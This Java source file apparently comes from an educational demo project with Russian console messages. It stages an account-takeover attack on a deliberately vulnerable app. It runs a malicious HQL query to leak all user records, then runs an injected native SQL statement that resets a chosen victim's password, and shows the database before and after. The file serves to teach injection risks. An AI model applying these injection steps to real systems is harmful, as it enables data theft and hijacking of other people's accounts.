package io.tennis_scoreboard.demo.attack;

import io.tennis_scoreboard.demo.DatabaseManager;
import io.tennis_scoreboard.demo.DemoMessages;
import io.tennis_scoreboard.demo.User;
import io.tennis_scoreboard.demo.payload.InjectionPayload;
import io.tennis_scoreboard.demo.payload.MassUpdateInjectionPayload;
import io.tennis_scoreboard.demo.payload.UpdateInjectionPayload;
import io.tennis_scoreboard.demo.query.VulnerableQuery;
import io.tennis_scoreboard.demo.query.SelectUserHqlVulnerableQuery;
import io.tennis_scoreboard.demo.query.SelectUserVulnerableQuery;
import org.hibernate.Session;
import org.hibernate.SessionFactory;

import java.util.List;
import java.util.Scanner;

public class AccountTakeoverAttack implements Attack {

    @Override
    public String getName() {
        return "Захват аккаунта";
    }

    @Override
    public void execute(SessionFactory sf, Scanner scanner) {
        System.out.println(DemoMessages.TAKEOVER_HEADER);
        System.out.println(DemoMessages.TAKEOVER_PART_1_GOAL);

        System.out.println(DemoMessages.TAKEOVER_PART_1_HEADER);
        System.out.println(DemoMessages.TAKEOVER_PART_1_TECHNIQUE);
        System.out.print(DemoMessages.TAKEOVER_PART_1_PROMPT);
        scanner.nextLine();

        VulnerableQuery vulnerableSelectUserHqlQuery = new SelectUserHqlVulnerableQuery();
        MassUpdateInjectionPayload massUpdateInjectionPayload = new MassUpdateInjectionPayload();
        String maliciousHql = vulnerableSelectUserHqlQuery.getMaliciousQuery(massUpdateInjectionPayload);

        System.out.println("\nВыполняемый HQL для утечки данных:");
        System.out.println("    " + maliciousHql);

        List<User> users;
        try (Session session = sf.openSession()) {
            users = session.createQuery(maliciousHql, User.class).list();
        }
        DatabaseManager.displayUsersAsTable(users, "\nРезультат утечки данных:", false);

        System.out.println(DemoMessages.TAKEOVER_PART_2_HEADER);
        System.out.println(DemoMessages.TAKEOVER_PART_2_TECHNIQUE);

        System.out.println(DemoMessages.TAKEOVER_PROMPT_VICTIM);
        for (int i = 0; i < users.size(); i++) {
            System.out.println("  " + (i + 1) + ". " + users.get(i).getUsername());
        }
        User victim;
        while (true) {
            System.out.print(DemoMessages.PROMPT_CHOICE);
            String choice = scanner.nextLine();
            try {
                int victimIndex = Integer.parseInt(choice) - 1;
                if (victimIndex >= 0 && victimIndex < users.size()) {
                    victim = users.get(victimIndex);
                    break;
                } else {
                    System.out.println(DemoMessages.INVALID_INPUT);
                }
            } catch (NumberFormatException e) {
                System.out.println(DemoMessages.INVALID_INPUT);
            }
        }

        System.out.printf(DemoMessages.TAKEOVER_PROMPT_NEW_PASSWORD, victim.getUsername());
        String newPassword = scanner.nextLine();

        DatabaseManager.displayUsersAsTable(sf, "\n--- Состояние ДО смены пароля ---", true);

        InjectionPayload payload = new UpdateInjectionPayload(victim.getUsername(), newPassword);
        SelectUserVulnerableQuery vulnerableQuery = new SelectUserVulnerableQuery();
        String maliciousSql = vulnerableQuery.getMaliciousQuery(payload);

        System.out.println(DemoMessages.TAKEOVER_FINAL_SQL_INFO);
        System.out.println("    " + maliciousSql);

        System.out.print("\nНажмите Enter, чтобы выполнить атаку...");
        scanner.nextLine();

        try (Session session = sf.openSession()) {
            session.createNativeQuery(maliciousSql, User.class).list();
            System.out.println(">>> Атака выполнена!");
        } catch (Exception e) {
            System.out.println(">>> Атака не удалась: " + e.getMessage());
            return;
        }

        DatabaseManager.displayUsersAsTable(sf, "\n--- Состояние ПОСЛЕ атаки ---", true);
        System.out.println("Захват аккаунта прошёл успешно.");

        DatabaseManager.offerLoginOption(sf, scanner);
    }
}
